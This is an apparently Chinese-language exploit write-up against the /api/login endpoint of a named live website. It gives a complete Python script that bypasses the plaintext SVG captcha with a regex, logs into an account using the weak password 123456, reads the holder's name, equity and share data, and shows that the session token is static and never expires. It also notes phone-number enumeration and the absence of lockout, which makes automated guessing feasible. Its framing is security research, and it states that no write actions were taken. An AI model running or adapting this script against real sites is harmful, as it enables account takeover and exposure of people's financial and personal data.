# 金砖储能 /api/login：弱口令 123456 + 静态永不过期 Bearer token

> 同一目标的验证码面见 **kb#29157**（`/api/captcha` 明文 SVG → 正则直读，100% 程序化过码 + `not_registered`/`bad_password` 手机号枚举）。
> 本条是**另一类缺陷**（弱凭据 + 会话设计），两条配合即构成「零成本持续登录」的完整链路。

## 原理
两件事叠加：

1. **弱口令命中**：`13800000000 / 123456` 直接登录成功，返回姓名/权益/份额/邀请码等真实资料。
2. **token 是静态常量**：同一账号两次独立登录（不同 `captchaId`、间隔 20 分钟）返回**逐字节相同**的 48 位 hex token。
   ⇒ 服务端不是签发会话，而是把 `hash(账号+盐)` 当 token → 永不轮换、重登不失效、登出也无法作废、泄露即永久可用。
   这使「一次口令命中」升级为「永久访问凭据」。

## 前置条件
- 零凭据开始；只需手机号 + 口令。
- 验证码无需 OCR：`GET /api/captcha` 返回的 `svg` 里 `<text>` 节点就是明文（见 kb#29157）。
- 建议直连（`requests(trust_env=False)` 或 `curl -k --noproxy '*'`）；本平台代理对部分请求会 TLS unexpected eof，遇错重试。

## 复现（四步）
```python
#!/usr/bin/env python3
# 依赖：requests（trust_env=False 直连）
import re, requests, json
requests.packages.urllib3.disable_warnings()
B = "https://50.zz2027.xyz"
S = requests.Session(); S.trust_env = False; S.verify = False

def captcha():
    j = S.get(f"{B}/api/captcha?t=1", timeout=15).json()
    code = "".join(re.findall(r"<text[^>]*>([^<]*)</text>", j["svg"]))   # 明文 SVG，无需 OCR
    return j["id"], code

cid, code = captcha()
r = S.post(f"{B}/api/login", json={"phone": "13800000000", "password": "123456",
                                   "captchaId": cid, "captchaCode": code}, timeout=15)
print(r.status_code, r.text)
#   命中 200 {"ok":true,"token":"<48hex>","name":"张三","phone":"13800000000","equity":500000,
#             "shares":83333.33333333333,"shareCode":"758066"}

TOK = r.json()["token"]

# ② 会话可用性 + 覆盖面（只读）
for p in ("/api/me", "/api/wallet", "/api/funds", "/api/invite", "/api/stock", "/api/storage"):
    rr = S.get(B + p, headers={"Authorization": "Bearer " + TOK}, timeout=15)
    print(p, rr.status_code, rr.text[:150])

# ③ 负对照：伪造 token 必须被拒（排除「任何 header 都 200」）
print(S.get(f"{B}/api/me", headers={"Authorization": "Bearer deadbeef"*6}, timeout=15).status_code)  # 401

# ④ 静态 token 证明：用新验证码再登录一次，比较 token 是否逐字节相同
cid2, code2 = captcha()
r2 = S.post(f"{B}/api/login", json={"phone": "13800000000", "password": "123456",
                                    "captchaId": cid2, "captchaCode": code2}, timeout=15)
print("SAME TOKEN:", r2.json()["token"] == TOK)     # True ⇒ 静态、无轮换
```

## 判据表
| 现象 | 结论 |
|---|---|
| `200 {"ok":true,"token":...}` + 真实姓名/权益 | 弱口令命中 |
| `/api/me` 等 200 返回本人数据 | token 是有效会话 |
| 伪造 token → `401 {"message":"未登录"}` | token 真实参与鉴权（负对照成立） |
| 两次不同 captchaId 登录 → token 完全相同 | **静态 token**，永不轮换/不可失效 |
| 连续错误口令无 429/锁定 | 无账号级反制，可自动化 |

## 失败常见原因
1. 不带验证码或复用旧 `captchaId` → `400 {"code":"bad_captcha"}`（该票一次性，必须**每次新取**）。
2. 拼 SVG 时漏 `<text>` → 取码错误；用 `re.findall(r"<text[^>]*>([^<]*)</text>", svg)` 顺序拼接。
3. 未注册号 → `404 {"code":"not_registered"}`；已注册但口令错 → `401 {"code":"bad_password"}`（判据别混）。
4. 走代理 → TLS unexpected eof；用 `trust_env=False` 或 `--noproxy '*'` 并重试。
5. 只看「登录成功」就下结论 → 静态 token 需要**两次登录比对**才能证明，否则可能是普通会话复用。

## 影响与边界（诚实）
- 命中账号持有权益（equity=500000）、份额、3100 元存储资产与 31 人团队结构 → 属资金类账户。
- **静态 token 是本条最值钱的部分**：一次泄露/一次日志留痕即长期可用，且用户改口令也未必能失效。
- 同站其他号（13300000000 / 13000000000 / 13900000001）用 123456 均失败 ⇒ **不是全站默认口令**，
  是单账号弱口令，因此不要把结论写成「批量默认口令」。
- 未做：未尝试写操作、未提现、未改动账户数据；未对其它号做字典尝试。